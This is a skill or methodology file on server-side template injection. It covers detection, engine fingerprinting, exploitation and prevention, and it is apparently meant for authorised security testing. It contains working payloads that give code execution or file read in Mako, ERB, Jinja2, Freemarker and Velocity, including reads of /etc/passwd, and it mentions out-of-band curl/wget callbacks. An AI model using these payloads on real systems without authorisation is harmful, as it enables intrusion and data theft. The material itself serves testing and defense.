---
name: server-side-template-injection
description: "Find and exploit server-side template injection (SSTI) when user input is concatenated into templates. Covers detection contexts, engine identification, RCE/file-read chains, sandboxed/custom-object exploitation, and prevention."
---

# Server-side template injection (SSTI)

SSTI occurs when user input is concatenated into a server-side template rather
than passed as data, causing template syntax to be evaluated server-side. It
often leads to RCE or file read.

Related skills: `os-command-injection`, `information-disclosure`,
`ssrf`, `client-side-template-injection`.

## 1. Detect

Contexts:

- **Plaintext context**: input rendered directly in template output. Test math:
  ```text
  ${7*7}
  {{7*7}}
  ```
  If output becomes `49`, template evaluation is occurring.
- **Code context**: input is placed inside a template expression, e.g.
  `engine.render("Hello {{" + greeting + "}}")`. Test by injecting HTML; then
  break out with template syntax:
  ```text
  data.username}}
  ```
  If output reflects `<tag>` outside the expression, injection may work.
- **Fuzzing** special characters: `${{<%[%'"}}%\` and inspect errors.

## 2. Identify the engine

Use invalid syntax to trigger engine errors and reveal name/version:

```text
<%=foobar%>
```

Try engine-specific math/probe payloads and compare evaluation. Common engines:

- Jinja2/Twig: `{{7*7}}`, `{{7*'7'}}` (Twig -> 49, Jinja2 -> 7777777)
- Freemarker: `${7*7}`, `<#assign ...>`
- Velocity: `#set($x=7*7)`
- Mako: `${7*7}`, `<% ... %>`
- ERB: `<%= 7*7 %>`
- Smarty: `{7*7}`
- Pebble, Handlebars, Thymeleaf: test documented syntax.

Read the engine's documentation and security notes for dangerous built-ins.

## 3. Exploit

### Basic RCE / file read

- **Mako**:
  ```text
  <% import os; x=os.popen('id').read() %>${x}
  ```
- **ERB**:
  ```text
  <%= Dir.entries('/') %>
  <%= File.open('/etc/passwd').read %>
  ```
- **Jinja2** (if not sandboxed):
  ```text
  {{ cycler.__init__.__globals__.os.popen('id').read() }}
  ```
  or `{{ ''.__class__.__mro__[1].__subclasses__() }}` to find usable classes.
- **Twig**: documented RCE chains via `_self`/filters/functions depending on
  version and sandbox.
- **Freemarker**:
  ```text
  ${"freemarker.template.utility.Execute"?new()("id")}
  ```
- **Velocity**:
  ```text
  $class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
  ```
- **Smarty** `{php}...{/php}` or documented function chains (version dependent).

Check the engine documentation for functions like `system`, `popen`, `exec`,
`read`, `include`, `file`, and object introspection.

### Sandboxed environments

Look for exposed objects and methods that can be chained:

- Java `ClassTool` / `$class.inspect(...).type...`
- Environment/self objects that list variables: `${T(java.lang.System).getenv()}`
- Built-in methods that return classes, constructors, loaders, or file APIs
- Brute-force variable names with Intruder/wordlists
- Developer-supplied objects (undocumented) often have dangerous methods; study
  their behavior by triggering errors and observing responses.

### Blind SSTI

If output is not reflected:

- Time-based payloads (engine-specific sleep/loop)
- OAST callbacks via `curl`/`wget`/DNS if command execution is possible
- Error-based: cause exceptions revealing file paths, versions, or object data
- File write to a web-accessible location where command execution allows it

## 4. Verification

Use a harmless probe (`7*7`, `id`, `whoami`, reading a known file) and record
exact input, engine, output, and impact. Avoid destructive commands.

## 5. Prevention

- Never concatenate user input into templates; pass it as data/context.
- Prefer logic-less template engines (e.g. Mustache) where feasible.
- If users must edit templates, treat them as privileged code and sandbox
  strictly; sandboxing is difficult and bypassable.
- Run template rendering in a locked-down container/service with minimal
  filesystem/network privileges and a restricted user.
- Keep template engines patched; disable dangerous built-ins/classes.
